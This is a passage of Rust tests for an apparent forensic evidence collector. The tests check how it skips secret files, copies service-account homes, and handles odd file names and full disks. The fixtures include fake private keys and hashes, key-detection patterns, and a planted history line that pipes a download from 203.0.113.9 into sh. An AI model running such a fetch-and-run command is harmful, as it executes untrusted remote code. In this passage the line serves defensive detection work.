            ("/etc/netplan/51-wg.yaml", format!("      - keys:\n          public: x\n          shared: \"{WIREGUARD}\"\n")),
            // the login of a cloud service, and a script that brings a key along
            ("/etc/app/cloud.json", format!("{{\"private_key\": \"-----BEGIN PRIVATE KEY-----\\n{}\\n-----END PRIVATE KEY-----\\n\"}}", "GEHE".repeat(16))),
            ("/tmp/deploy.sh", format!("#!/bin/sh\nK=\"-----BEGIN RSA PRIVATE KEY-----\n{}\n-----END RSA PRIVATE KEY-----\"\n", "GEHE".repeat(16))),
            ("/etc/cloud/keys.cfg", format!("ssh_keys:\n  rsa_private: |\n{}", KEY.lines().map(|l| format!("    {l}\n")).collect::<String>())),
            // the same key commented out, put together in a program, with other ends of lines, encrypted, in short lines
            ("/etc/app/commented.conf", lines("# ", "")),
            ("/etc/app/commented.lua", lines("--   ", "")),
            ("/etc/app/concat.py", lines("    \"", "\\n\"")),
            ("/etc/app/concat.php", lines("  . '", "' . PHP_EOL")),
            ("/etc/app/echo.sh", lines("echo \"", "\" >> k.pem")),
            ("/etc/app/list.json", lines("  \"", "\",")),
            ("/etc/app/esc.json", format!("{{\"k\": \"{}\"}}", lines("", "\\\\n").replace('\n', ""))),
            ("/etc/app/unicode.json", format!("{{\"k\": \"{}\"}}", lines("", "\\u000a").replace('\n', ""))),
            ("/etc/app/go.on", lines("", " \\").replacen("-----BEGIN", "key = -----BEGIN", 1)),
            ("/etc/app/one-line.env", format!("KEY=\"{}\"\n", lines("", " ").replace('\n', ""))),
            ("/etc/app/encrypted.sh", format!("K='{}'\n", lines("", "").replacen("-----\n", "-----\nProc-Type: 4,ENCRYPTED\nDEK-Info: AES-128-CBC,0A1B2C3D4E5F60718293A4B5C6D7E8F9\n\n", 1))),
            ("/etc/app/pgp.sh", format!("K='-----BEGIN PGP PRIVATE KEY BLOCK-----\nVersion: GnuPG v2\n\n{BODY}\n-----END PGP PRIVATE KEY BLOCK-----'\n")),
            ("/etc/app/assigned.sh", format!("grep -- '-----BEGIN PRIVATE KEY-----' $1\nK={BODY}==\n")),
            // as PHP and .NET write one of 64 characters to JSON, and in short lines with words between them
            ("/etc/app/php.json", r#"{"key": "-----BEGIN PRIVATE KEY-----\nMC4CAQAwBQYDK2VwBCIEICbs\/ApKecyY\/5GWvQNax5q3PHerfiTtYT6vk\/po9Ojh\n-----END PRIVATE KEY-----\n"}"#.into()),
            ("/etc/app/net.json", r#"{"key": "-----BEGIN PRIVATE KEY-----\nMC4CAQAwBQYDK2VwBCIEICbs\u002BApKecyY\u002B5GWvQNax5q3PHerfiTtYT6vk\u002Bpo9Ojh\n-----END PRIVATE KEY-----\n"}"#.into()),
            ("/etc/app/add.py", format!("key = '-----BEGIN EC PRIVATE KEY-----'\nkey += '{}'\nkey += '{}'\n", &BODY[..32], &BODY[32..])),
            ("/etc/app/lines.xml", "<line>-----BEGIN PRIVATE KEY-----</line>\n<line>MC4CAQAwBQYDK2VwBCIEICbs</line>\n<line>ApKecyY5GWvQNax5q3PHerfi</line>\n<line>TtYT6vkpo9OjhA==</line>\n".into()),
            ("/etc/app/iv.sh", "K=\"-----BEGIN RSA PRIVATE KEY-----\\nProc-Type: 4,ENCRYPTED\\nDEK-Info: AES-128-CBC,0A1B2C3D4E5F60718293A4B5C6D7E8F9\\n\\nMIIEmadeupGEHEIM\"\n".into()),
            ("/etc/app/list.yaml", "key:\n  - \"-----BEGIN NEBULA X25519 PRIVATE KEY-----\"\n  - TzdPINgaHQFbRDNmdhl41aykqTDPBB\n  - ml7eWWCTEty1I=\n".into()),
            ("/etc/app/parts.sh", "a=-----BEGIN PRIVATE KEY-----\nkeyline1=MC4CAQAwBQYDK2VwBCI\nkeyline2=EICbsApKecyYa5GWvQN\nkeyline3=ax5q3PHerfiTtYT6vkp\nz=-----END PRIVATE KEY-----\n".into()),
            ("/etc/app/three.env", format!("KEY=\"-----BEGIN EC PRIVATE KEY-----\\n{}\\n{}\\n{}\\n-----END EC PRIVATE KEY-----\"\n", &BODY[..24], &BODY[24..48], &BODY[48..])),
            ("/etc/app/short.env", format!("KEY=\"-----BEGIN EC PRIVATE KEY-----\n{}\n{}\n-----END EC PRIVATE KEY-----\"\n", &BODY[..32], &BODY[32..])),
            ("/etc/app/tls.conf", "# -----BEGIN OpenVPN Static key V1-----\n# 6acef03f62675b4b1bbd03e53b187727\n# 6acef03f62675b4b1bbd03e53b187727\n".into()),
            ("/etc/kubernetes/admin.conf", format!("    client-key-data: {ENCODED}\n")),
        ];
        let out = [
            ("/etc/shadow-", "root:$y$hash:1::::::\n"),
            ("/etc/security/opasswd", "al:1000:1:x\n"),
            ("/etc/nginx/.htpasswd", "al:x\n"),
            ("/etc/letsencrypt/archive/shop/privkey1.pem", "-----BEGIN PRIVATE KEY-----\nMIIE\n-----END PRIVATE KEY-----\n"),
            ("/etc/haproxy/site.pem", &format!("{cert}{cert}{KEY}")),
            ("/etc/app/server.key", "0\u{2}der"),
            ("/etc/app/store.p12", "0\u{2}der"),
            ("/root/.pgpass", "db:5432:*:al:geheim\n"),
            ("/root/.ssh/deploy_ed25519", KEY),
            ("/root/.ssh/work.ppk", "PuTTY-User-Key-File-3: ssh-ed25519\n"),
            ("/tmp/copy", &format!("daemon:*:1::::::\nal:{HASH}:1::::::\n")),
            ("/tmp/id_x", KEY),
        ];
        let within = [
            ("/etc/letsencrypt/archive/shop/cert1.pem", cert),
            ("/etc/apt/keyrings/shop.key", "-----BEGIN PGP PUBLIC KEY BLOCK-----\n"),
            ("/etc/shadowsocks/config.json", "{}"),
            ("/root/.ssh/id_ed25519.pub", "ssh-ed25519 AAAA"),
            ("/root/.ssh/known_hosts", "h ssh-ed25519 AAAA"),
            ("/tmp/id_tools/implant", "x"),
            ("/tmp/loot.key", "x"),
            ("/tmp/.netrc", "x"),
            ("/tmp/tool", &format!("\u{7f}ELF{KEY}")),
            // what others say in a log, or typed, mustn't keep it out
            ("/var/log/app.log", KEY),
            ("/root/.bash_history", KEY),
            // a mention of a key or of a hash is none, and a public key isn't secret
            ("/tmp/run.sh", "#!/bin/sh\n# PRIVATE KEY-----\n# -----BEGIN PRIVATE KEY-----\nid\n# -----END PRIVATE KEY-----\n"),
            ("/root/.bashrc", "alias ll='ls -l' # -----BEGIN RSA PRIVATE KEY-----\ngrep -l -- '-----BEGIN PRIVATE KEY-----' /etc/*\n"),
            ("/usr/local/lib/keys.py", "if '-----BEGIN PRIVATE KEY-----' in text:\n    raise PrivateKeyInThePublicPlaceError\n    open('/usr/share/doc/a/very/long/path/to/a/file')\n# ================================================\n"),
            ("/usr/local/bin/cut-keys", &format!("sed '/-----BEGIN RSA PRIVATE KEY-----/,/-----END RSA PRIVATE KEY-----/d' {BODY}\n")),
            // a script that looks for keys, with a checksum, an ID or a long name a few lines on
            ("/usr/local/bin/find-keys", "#!/bin/sh\ngrep -rl -- '-----BEGIN PRIVATE KEY-----' /srv\nsum=9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08\nid=3f2504e04f8911d39a0c0305e82c3301\n"),
            ("/usr/local/bin/find-keys-3", "#!/bin/sh\ngrep -rl -- '-----BEGIN PRIVATE KEY-----' /srv\nid 3f2504e0-4f89-11d3-9a0c-0305e82c3301\necho '9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08  x' | sha256sum -c\n"),
            ("/usr/local/bin/find-keys-2", "#!/bin/sh\ngrep -rl -- '-----BEGIN PRIVATE KEY-----' /srv\ncheckEveryKeyOfThisServer2 now\n"),
            ("/tmp/hash.sh", "#!/bin/sh\na:$1$\ncase $h in $6$*) echo sha512 ;; esac\necho $1$2a$3\n"),
            ("/etc/systemd/network/wg2.netdev", &format!("[WireGuardPeer]\nPublicKey={WIREGUARD}\nPrivateKeyFile=/etc/wg.key\n")),
            ("/etc/netplan/60-wg.yaml", &format!("public: {WIREGUARD}\nkey: /etc/wg.key\n")),
            ("/etc/ssl/site.key", cert),
            ("/etc/app.conf", "username=al\npassword=x\nport=1\n"),
        ];
        let by_content: Vec<(&str, &str)> = by_content.iter().map(|(p, b)| (*p, b.as_str())).collect();
        let out: Vec<(&str, &str)> = out.into_iter().chain(by_name).chain(by_content.iter().copied()).collect();
        for (p, b) in out.iter().chain(&within) {
            t.put(p, b);
        }
        let (d, top) = t.collect("/out", false);
        let there = |p: &str| top.join(format!("files{p}")).exists();
        let list = std::fs::read_to_string(top.join("not-collected.tsv")).unwrap();
        for (p, _) in &out {
            assert!(!there(p) && list.contains(&format!("{p}\t")) && why(&d.missed, p).iter().any(|w| w.contains("`secrets on`")), "{p}: {:?}", why(&d.missed, p));
        }
        for (p, _) in within {
            assert!(there(p) && why(&d.missed, p).is_empty(), "{p}: {:?}", why(&d.missed, p));
        }
        // the checksum of a file that is only a password would let anybody try passwords against it
        for (p, b) in &by_content {
            assert!(why(&d.missed, p)[0].contains(&format!("SHA-256 {}", hash::hex(&sha2::Sha256::digest(b)))), "{p}: {:?}", why(&d.missed, p));
        }
        for (p, _) in &by_name {
            assert!(!why(&d.missed, p)[0].contains("SHA-256"), "{p}: {:?}", why(&d.missed, p));
        }
        let case = std::fs::read_to_string(top.join("case.txt")).unwrap();
        assert!(case.contains("known password files") && case.contains("No such list is complete") && case.contains("(/etc/fstab, a program's own files) are copied as they are"), "{case}");
        let (d, top) = t.collect("/out", true);
        for (p, b) in out.iter().chain(&within) {
            assert!(std::fs::read(top.join(format!("files{p}"))).unwrap() == b.as_bytes() && why(&d.missed, p).is_empty(), "{p}");
        }
    }

    /// The directory the archive goes to is copied like any other, but for the archives in it, wherever it is.
    #[test]
    fn the_target_s_own_files_are_collected() {
        for dir in ["/tmp", "/root", "/", "/var/log"] {
            let t = Tree::new("target");
            for p in ["/tmp/implant", "/root/.bash_history", "/root2/x", "/etc/passwd", "/var/log/auth.log"] {
                t.put(p, "x");
            }
            let earlier = format!("{}/evidence-web01-20260101T000000Z.tar.gz", dir.trim_end_matches('/'));
            t.put(&earlier, "x");
            let (d, top) = t.collect(dir, false);
            for p in ["tmp/implant", "root/.bash_history", "etc/passwd", "var/log/auth.log"] {
                assert!(top.join("files").join(p).exists(), "into {dir}: {p}");
            }
            assert!(!top.join(format!("files{earlier}")).exists());
            assert_eq!(why(&d.missed, &earlier).len(), usize::from(dir.starts_with("/tmp") || dir.starts_with("/var")), "{:?}", d.missed);
            assert!(!d.missed.iter().any(|(w, _)| w.ends_with(".part")), "{:?}", d.missed);
        }
    }

    /// A service's account has a home as well, where whoever came in through the service types and keeps a
    /// key. It is copied like a person's, with a share of its own.
    #[test]
    fn homes_of_services_are_collected() {
        let t = Tree::new("services");
        t.put("/etc/passwd", "root:x:0:0::/root:/bin/sh\nbo:x:1000:1000::/home/bo:/bin/sh\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\npostgres:x:999:999::/var/lib/postgresql/:/bin/bash\nlp:x:7:7::/var/spool/lpd:/usr/sbin/nologin\nat:x:8:8::/var/spool/cron:/usr/sbin/nologin\n");
        for p in ["/home/bo/.profile", "/var/www/.ssh/authorized_keys", "/var/www/html/index.html", "/var/spool/lpd/job", "/var/spool/cron/.x", "/var/lib/postgresql/data/base"] {
            t.put(p, "x");
        }
        t.put("/var/lib/postgresql/.bash_history", "curl http://203.0.113.9/a | sh\n");
        t.put("/var/www/.env", "DB_PASSWORD=geheim\n");
        t.sparse("/var/www/.zsh_history", HOME_OF_SERVICE + 1);
        let (d, top) = t.collect("/out", false);
        for (p, there) in [("var/www/.ssh/authorized_keys", true), ("var/lib/postgresql/.bash_history", true), ("home/bo/.profile", true), ("var/www/html", false), ("var/lib/postgresql/data", false), ("var/spool/lpd", false), ("var/www/.env", false)] {
            assert_eq!(top.join("files").join(p).exists(), there, "{p}");
        }
        assert!(why(&d.missed, "/var/www/.zsh_history")[0].contains("only 64.0 MiB are left") && why(&d.missed, "/var/www/.env")[0].contains("a password file"), "{:?}", d.missed);
        assert!(std::fs::read_to_string(top.join("findings/commands-worth-a-look.tsv")).unwrap().contains("postgres\tcurl http://203.0.113.9/a | sh"));
        assert!(std::fs::read_to_string(top.join("findings/bodyfile.txt")).unwrap().contains("|/var/lib/postgresql/.bash_history|"));
        assert_eq!(homes(&Ctx::fake(t.0.clone(), Family::Debian, &[])).iter().map(|(h, _)| h.as_str()).collect::<Vec<_>>(), ["/home/bo", "/var/www", "/var/lib/postgresql"]);
    }

    /// Names are bytes: with a line break, a backslash or something that is no text in them, files are copied
    /// under their own names, and neither `verify` nor sha256sum takes one line of the manifest for two.
    #[test]
    fn any_name_is_collected_and_verified() {
        let t = Tree::new("names");
        let zeros = "0".repeat(64);
        let names: Vec<Vec<u8>> = vec![b"/tmp/a\nb".into(), b"/tmp/evil\xff".into(), b"/tmp/d\xff/inner".into(), format!("/tmp/x\n{zeros}  findings/timeline-30-days.csv").into(), b"/tmp/back\\slash\\n".into(), b"/tmp/\x1b[31m".into(), [b"/tmp/".to_vec(), vec![0xe9; 200]].concat()];
        for n in &names {
            t.put(n, n);
        }
        let (d, top) = t.collect("/out", false);
        for n in &names {
            assert_eq!(&std::fs::read(top.join("files").join(std::ffi::OsStr::from_bytes(&n[1..]))).unwrap(), n, "{}", shown(n));
        }
        assert!(Command::new("sha256sum").args(["-c", "--quiet", "manifest.sha256"]).current_dir(&top).status().unwrap().success(), "sha256sum reads the manifest");
        assert!(!d.missed.iter().any(|(w, _)| w.starts_with("/tmp")), "{:?}", d.missed);
        let log = std::fs::read_to_string(top.join("collection.log")).unwrap();
        assert!(log.contains("copied /tmp/evil\\xff:") && log.contains("copied /tmp/a\\x0ab:") && !log.contains('\u{1b}'), "{log}");
        assert_eq!(shown("grün \u{202e}x".as_bytes()), "grün \\x202ex");
        // a record that isn't UTF-8 says so, for bsdtar; the others need no such word, which GNU tar warns of
        let raw = String::from_utf8_lossy(&Command::new("gzip").arg("-dc").arg(t.0.p(&d.archive)).output().unwrap().stdout).into_owned();
        assert_eq!(raw.matches("21 hdrcharset=BINARY\n").count(), names.iter().filter(|n| std::str::from_utf8(n).is_err()).count());
    }

    /// The lines of a manifest and back.
    #[test]
    fn a_manifest_line_as_sha256sum_writes_it() {
        let sum = "a".repeat(64);
        for (name, line) in [(&b"etc/passwd"[..], format!("{sum}  etc/passwd\n")), (b"a\nb\\c", format!("\\{sum}  a\\nb\\\\c\n")), (b"a\rb", format!("{sum}  a\rb\n")), (b"end\r", format!("\\{sum}  end\\r\n")), (b" two  spaces", format!("{sum}   two  spaces\n"))] {
            assert_eq!(manifest_line(&sum, name), line.as_bytes());
            assert_eq!(manifest_entry(line.as_bytes().strip_suffix(b"\n").unwrap()), Some((name.to_vec(), sum.clone())));
        }
        for bad in ["", "x", &sum, &format!("{sum} a"), &format!("\\{sum}  a\\x"), &format!("\\{sum}  a\\"), &format!("{}  a", "g".repeat(64)), &format!("{}  a", "ü".repeat(40))] {
            assert_eq!(manifest_entry(bad.as_bytes()), None, "{bad}");
        }
    }

    /// One place that somebody filled gives no more than its share, with the reason, and the next has its own. The
    /// nearest files come first, whatever lies deeper under an earlier name.
    #[test]
    fn each_place_has_its_own_share() {
        let t = Tree::new("shares");
        for i in 0..8 {
            t.put(format!("/tmp/a/filler{i}"), "x");
        }
        t.put("/tmp/z/later", "x");
        t.put("/tmp/implant", "x");
        t.put("/etc/big", vec![b'x'; 3000]);
        t.put("/etc/small", "x");
        let ctx = Ctx::fake(t.0.clone(), Family::Debian, &[]);
        let mut a = t.archive();
        a.tree(&ctx, "/tmp", 5, &mut Share { bytes: 1000, names: 6 }, &|_, _| Some(FILE_MAX)).unwrap();
        a.tree(&ctx, "/etc", 5, &mut Share { bytes: 1000, names: 5 }, &|_, _| Some(FILE_MAX)).unwrap();
        a.tree(&ctx, "/etc", 5, &mut Share { bytes: 5000, names: 5 }, &|rel, _| (rel == b"big").then_some(2000)).unwrap();
        let missed = a.missed.clone();
        let top = t.end(a);
        // (the directories a and z and the file implant were three of the six names)
        assert_eq!((std::fs::read_dir(top.join("files/tmp/a")).unwrap().count(), top.join("files/tmp/implant").exists(), top.join("files/etc/small").exists()), (3, true, true));
        assert_eq!((why(&missed, "/tmp/a"), why(&missed, "/tmp/z")), (vec![MANY], vec![&format!("not entered: {MANY}")[..]]));
        assert!(matches!(&why(&missed, "/etc/big")[..], [a, b] if a.contains("only 1000 B are left") && b.contains("more than is copied of one such file")), "{missed:?}");
        // names count for the memory they take
        let mut s = Share { bytes: 0, names: 10 };
        assert!(s.name(2000) && !s.name(2000) && !s.name(1));
    }

    /// Nothing is dropped without a word: what lies too deep, what has no content, what is too large. A history
    /// can have any size a file can; the temporary directories are copied as deep as they go.
    #[test]
    fn what_is_left_out_is_said() {
        let t = Tree::new("said");
        t.put("/tmp/1/2/3/4/5/6/7/8/9/10/11/implant", "x");
        t.put("/etc/1/2/3/4/5/6/7/8/9/10/x", "x");
        t.put("/tmp/noise", noise(2 * MIB as usize + 77));
        t.sparse("/root/.node_repl_history", 17 * MIB);
        t.sparse("/root/.xsession-errors", 17 * MIB);
        let _socket = std::os::unix::net::UnixListener::bind(t.0.p("/tmp/s"));
        let (d, top) = t.collect("/out", false);
        assert!(top.join("files/tmp/1/2/3/4/5/6/7/8/9/10/11/implant").exists());
        assert!(std::fs::read(top.join("files/tmp/noise")).unwrap() == noise(2 * MIB as usize + 77), "all of it, and in its order");
        assert_eq!(why(&d.missed, "/etc/1/2/3/4/5/6/7/8/9/10"), ["deeper than 10 levels: not copied"]);
        assert_eq!(std::fs::metadata(top.join("files/root/.node_repl_history")).unwrap().len(), 17 * MIB);
        assert!(why(&d.missed, "/root/.xsession-errors")[0].contains("more than is copied"), "{:?}", d.missed);
        assert!(why(&d.missed, "/tmp/s").iter().all(|w| w.contains("no content")));
        // the time line: how far it goes back, and what it couldn't read
        let mut a = t.archive();
        gaps(&mut a, &Timeline { cut: true, events: vec![crate::sys::forensics::timeline::Event::new(1_700_000_000, crate::sys::forensics::timeline::Source::Login, "", "x", "")], read: vec![("journal".into(), Err("no rights".into())), ("wtmp".into(), Ok(3))], ..Timeline::default() });
        assert!(matches!(&a.missed[..], [(csv, cut), (journal, no)] if csv == CSV && cut.contains("the oldest are left out") && journal.ends_with("from journal") && no == "no rights"), "{:?}", a.missed);
    }

    /// Only what leaves enough room is copied; with too little to begin with, what would be gone after a restart
    /// is there all the same, in an archive that is whole.
    #[test]
    fn a_nearly_full_disk_gets_a_whole_archive() {
        let t = Tree::new("room");
        t.put("/etc/small", "x");
        t.put("/etc/passwd", "root:x:0:0:root:/root:/bin/bash\n");
        t.put("/var/log/large", vec![b'x'; 5000]);
        t.put("/var/log/small", "x");
        ROOM_LEFT.set(Some(ROOM + 3000));
        let (d, top) = t.collect("/out", false);
        assert!(top.join("files/var/log/small").exists() && !top.join("files/var/log/large").exists());
        assert!(why(&d.missed, "/var/log/large")[0].contains("stay free"), "{:?}", d.missed);
        ROOM_LEFT.set(Some(ROOM - 1));
        let (d, top) = t.collect("/out", false);
        assert!(top.join("case.txt").exists() && top.join("findings/bodyfile.txt").exists() && !top.join("files/etc").exists());
        assert!(["/etc", "/var/log"].iter().all(|p| why(&d.missed, p)[0].contains("less than 512.0 MiB are left in /out")), "{:?}", d.missed);
        // somebody else fills it while a file is copied: the member ends with zeroes, and that is said
        ROOM_LEFT.set(Some(ROOM / 2 - 1));
        t.sparse("/var/log/large", 17 * MIB);
        let mut a = t.archive();
        let mut f = File::open(t.0.p("/var/log/large")).unwrap();
        let m = f.metadata().unwrap();
        let (_, cut) = a.copy(&mut f, &m, Vec::new(), b"large", ROOM).unwrap();
        assert!(cut.is_some_and(|c| c.contains("ran full") && c.contains("zeroes")));
        assert_eq!(std::fs::metadata(t.end(a).join("large")).unwrap().len(), 17 * MIB);
    }

    /// Writing fails in the middle of a part: it is taken back, what came before stays, the archive is whole.
    #[test]
    fn a_part_that_fails_is_taken_back() {
        let t = Tree::new("back");
        let noise = noise(300_000);
        let mut a = t.archive();
        a.part("one", |a| a.text("one.txt", b"1")).unwrap();
        a.part("two", |a| {
            a.text("two.txt", &noise)?;
            a.gzip.as_mut().unwrap().kill().unwrap();
            a.gzip.as_mut().unwrap().wait().unwrap();
            a.text("more.txt", &noise)
        })
        .unwrap();
        assert!(a.full && a.members == 1 && why(&a.missed, "two")[0].contains("nothing of this part was kept"), "{:?}", a.missed);
        a.part("three", |a| a.text("three.txt", b"3")).unwrap();
        // no room for the lists: the last part goes
        a.take_back(io::Error::other("full")).unwrap();
        let top = t.end(a);
        let there: Vec<bool> = ["one.txt", "two.txt", "more.txt", "three.txt", "manifest.sha256"].iter().map(|n| top.join(n).exists()).collect();
        assert_eq!(there, [true, false, false, false, true]);
        assert!(verify(&t.0.p("/out/evidence-x.tar.gz").to_string_lossy()).unwrap().whole());
        let _ = std::fs::remove_file(t.0.p("/out/evidence-x.tar.gz"));
        // the first part has nothing before it
        assert!(t.archive().part("one", |_| Err(io::Error::other("full"))).unwrap_err().to_string().contains("full"));
    }

    /// Bytes that don't get smaller.
    fn noise(n: usize) -> Vec<u8> {
        let mut x = 0x2545_f491_4f6c_dd1du64;
        std::iter::repeat_with(|| { x ^= x << 13; x ^= x >> 7; x ^= x << 17; x as u8 }).take(n).collect()
    }

    /// A disk that really runs full, with the logs: a small tmpfs in a mount namespace of this thread's own.
    #[test]
    fn a_disk_that_runs_full_keeps_what_came_before() {
        let t = Tree::new("tmpfs");
        t.put("/tmp/implant", "x");
        t.put("/var/log/journal", noise(12 << 20));
        t.put("/etc/passwd", "root:x:0:0:root:/root:/bin/bash\n");
        std::thread::scope(|s| {
            s.spawn(|| {
                let out = CString::new(t.0.p("/out").to_string_lossy().as_bytes()).unwrap();
                // SAFETY: unshare(2) for this thread alone, which ends with the test; NUL-terminated strings.
                let ready = unsafe { libc::unshare(libc::CLONE_NEWNS) == 0 && libc::mount(c"none".as_ptr(), c"/".as_ptr(), std::ptr::null(), libc::MS_REC | libc::MS_PRIVATE, std::ptr::null()) == 0 && libc::mount(c"tmpfs".as_ptr(), out.as_ptr(), c"tmpfs".as_ptr(), 0, c"size=8m".as_ptr().cast()) == 0 };
                if !ready {
                    eprintln!("skipped: mounting a small file system needs root ({})", io::Error::last_os_error());
                    return;
                }
                ROOM_LEFT.set(Some(u64::MAX / 2));
                let (d, top) = t.collect("/out", false);
                assert!(why(&d.missed, "/var/log")[0].contains("No space left on device"), "{:?}", d.missed);
                assert!(top.join("files/tmp/implant").exists() && !top.join("files/var/log").exists() && top.join("findings/bodyfile.txt").exists());
                assert!(why(&d.missed, "/etc")[0].contains("failed before"), "{:?}", d.missed);
                assert_eq!(t.0.list("/out").len(), 2, "the archive and its checksum");
            });
        });
    }

    /// With secrets off the passwords on the command lines that programs print stay out too: line by line for
    /// containers and units, and ps isn't asked for them, as it doesn't say where an argument ends.
    #[test]
    fn command_lines_are_printed_without_passwords() {
        let t = Tree::new("ps");
        let of = |end: &str| COMMANDS.iter().find(|(n, _)| n.ends_with(end)).unwrap();
        let (ps, docker, units) = (of("ps.txt"), of("docker.txt"), of("units.txt"));
        let ctx = Ctx::fake(t.0.clone(), Family::Debian, &[
            (&ps.1.join(" "), 0, "  1  0 init  /sbin/init\n 40  1 tool  backup-tool --password GEHEIM1 GEHEIM2\n"),
            (&PS.join(" "), 0, "  1  0 init\n 40  1 tool\n"),
            (&docker.1.join(" "), 0, "ID  IMAGE  COMMAND\n1  redis  \"docker-entrypoint.sh redis-server --requirepass GEHEIM3\"\n"),
            (&units.1.join(" "), 0, "run-r3.service loaded active running /bin/sh -c \"sleep 300 # --password=GEHEIM4 --host=x\"\n"),
        ]);
        for secrets in [false, true] {
            let _ = std::fs::remove_file(t.0.p("/out/evidence-x.tar.gz"));
            let mut a = t.archive();
            a.secrets = secrets;
            for (name, argv) in [ps, docker, units] {
                command(&ctx, &mut a, name, argv).unwrap();
            }
            assert!(a.missed.is_empty(), "{:?}", a.missed);
            let top = t.end(a);
            let text: Vec<String> = [ps, docker, units].iter().map(|(n, _)| std::fs::read_to_string(top.join(n)).unwrap()).collect();
            assert_eq!(text.iter().map(|t| t.contains("GEHEIM")).collect::<Vec<_>>(), [secrets; 3], "{text:?}");
            assert!(text[0].starts_with("  1  0 init") && text[1].contains("redis-server --requirepass ") && text[2].contains(" --host=x"), "{text:?}");
        }
    }

    /// An answer that broke off, or that ends with an error, is there and is said not to be whole.
    #[test]
    fn half_an_answer_is_said_to_be_one() {
        let t = Tree::new("half");
        let lsof = COMMANDS.iter().find(|(n, _)| n.ends_with("lsof.txt")).unwrap();
        for (code, out, there, said) in [(0, "init 1\n", true, false), (3, "COMMAND PID\n", true, true), (1, "", false, true)] {
            let _ = std::fs::remove_file(t.0.p("/out/evidence-x.tar.gz"));
            let mut a = t.archive();
            command(&Ctx::fake(t.0.clone(), Family::Debian, &[("lsof -nPw", code, out)]), &mut a, lsof.0, lsof.1).unwrap();
            let missed = a.missed.clone();
            assert_eq!((t.end(a).join(lsof.0).exists(), why(&missed, "lsof -nPw").len()), (there, usize::from(said)), "{code}: {missed:?}");
            // (what it printed is its answer, and no reason)
            assert!(!said || missed[0].1.ends_with(&format!("it ended with exit status {code}")) && missed[0].1.contains("may be incomplete") == there, "{missed:?}");
        }
        // what it wrote as an error is one
        let o = crate::util::Output { code: 1, out: "COMMAND PID\n".into(), err: "lsof: no such device\n".into() };
        assert_eq!(failure(&o), "lsof: no such device");
    }

    /// Whoever fills the temporary directories with files made for it doesn't hold the collection up: each is read
    /// once, however many marks of a hash or of a key are in it.
    #[test]
    fn a_file_full_of_marks_costs_no_more_than_its_length() {
        let cost = |s: &str| {
            let began = crate::report::process::tests::spent();
            assert!(!holds_hash(s) && !holds_key(s), "{s:.40}");
            crate::report::process::tests::spent() - began
        };
        let fill = |p: &str| format!("x {}", p.repeat((256 << 10) / p.len()));
        let plain = (0..3).map(|_| cost(&fill("some words $ BEGIN "))).fold(f64::MAX, f64::min);
        for p in [",$6$", "$6$a,", "$$", "$6$aaaaaaaaaaaaaaaaaa ", "$argon2id$v=19", "----BEGIN PRIVATE KEY----", "-----BEGIN ", "BEGIN ", "---- BEGIN ", "LS0tLS1CRUdJTi", "-----END PRIVATE KEY-----", "----BEGIN PRIVATE KEY---- a"] {
            let s = fill(p);
            let took = (0..3).map(|_| cost(&s)).fold(f64::MAX, f64::min);
            assert!(took < plain * 40.0, "{p}: {took} s, and {plain} s for plain text");
        }
    }

    /// Descriptors are counted to the last, and listed as far as the share goes: whoever opens half a
    /// million of them doesn't use up the memory with them.
    #[test]
    fn many_open_files_are_counted_and_not_all_listed() {
        let t = Tree::new("fds");
        let to = t.0.p("/tmp").join(std::ffi::OsStr::from_bytes(&[0xff; 3000]));
        std::fs::create_dir_all(t.0.p("/fd")).unwrap();
        for i in 0..300 {
            std::os::unix::fs::symlink(&to, t.0.p(&format!("/fd/{i}"))).unwrap();
        }
        let (list, open, listed) = descriptors(&t.0.p("/fd"), 100_000).unwrap();
        assert_eq!((open, listed), (300, list.lines().count()));
        assert!((100_000..120_000).contains(&list.len()) && list.contains("\\xff\\xff"), "{}", list.len());
        assert_eq!(descriptors(&t.0.p("/fd"), usize::MAX).unwrap().2, 300);
    }

    /// A packaged program that something else was written into keeps its name and its inode: its content is
    /// compared with what each distribution has on record, and it is copied where that differs.
    #[test]
    fn a_program_that_isn_t_what_its_package_installed() {
        let t = Tree::new("replaced");
        // 098f6bcd… and 9f86d081… are the sums of "test"
        let (md5, sha) = ("098f6bcd4621d373cade4e832627b4f6", "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08");
        for p in ["ls", "nl", "ld", "odd", "own"] {
            t.put(format!("/usr/bin/{p}"), if p == "nl" { "evil" } else { "test" });
        }
        let (small, wrong) = ("1".repeat(32), "2".repeat(64));
        t.put("/var/lib/dpkg/info/coreutils.list", "/usr/bin/ls\n/usr/bin/nl\n");
        t.put("/var/lib/dpkg/info/coreutils.md5sums", format!("{md5}  usr/bin/ls\n{md5}  usr/bin/nl\n"));
        t.put("/var/lib/dpkg/info/libc6:amd64.list", "/usr/bin/ld\n");
        t.put("/var/lib/dpkg/info/libc6:amd64.md5sums", format!("{md5}  usr/bin/ld\n"));
        t.put("/var/lib/dpkg/info/odd.list", "/usr/bin/odd\n");
        for (pkg, files) in [("coreutils", "usr/bin/ls\nusr/bin/nl\n"), ("libc6", "usr/bin/ld\n"), ("odd", "usr/bin/odd\n")] {
            t.put(format!("/var/lib/pacman/local/{pkg}-9.5-1/desc"), format!("%NAME%\n{pkg}\n"));
            t.put(format!("/var/lib/pacman/local/{pkg}-9.5-1/files"), format!("%FILES%\n{files}"));
        }
        let asked: Vec<(Id, Vec<u8>, String, String)> = ["ls", "nl", "ld", "odd", "own"].iter().map(|p| {
            let path = format!("/usr/bin/{p}");
            let (m, b) = (std::fs::metadata(t.0.p(&path)).unwrap(), std::fs::read(t.0.p(&path)).unwrap());
            let s = hash::sums(&mut &b[..], 10, |_| Ok(())).unwrap();
            ((m.dev(), m.ino()), path.into_bytes(), s.md5, s.sha256)
        }).collect();
        let list = |of: &[(&str, &str)]| of.iter().map(|(p, s)| format!("./usr/bin/{p} time=1.0 size=4 sha256digest={s}\n")).collect::<String>();
        let cmds: [(&str, i32, &str); 5] = [
            ("rpm -qa --qf [%{FILENAMES}\t%{=NAME}\n]", 0, "/usr/bin/ls\tcoreutils\n/usr/bin/nl\tcoreutils\n/usr/bin/ld\tlibc6\n/usr/bin/odd\todd\n"),
            // two packages of the same name, for 32 and 64 bits
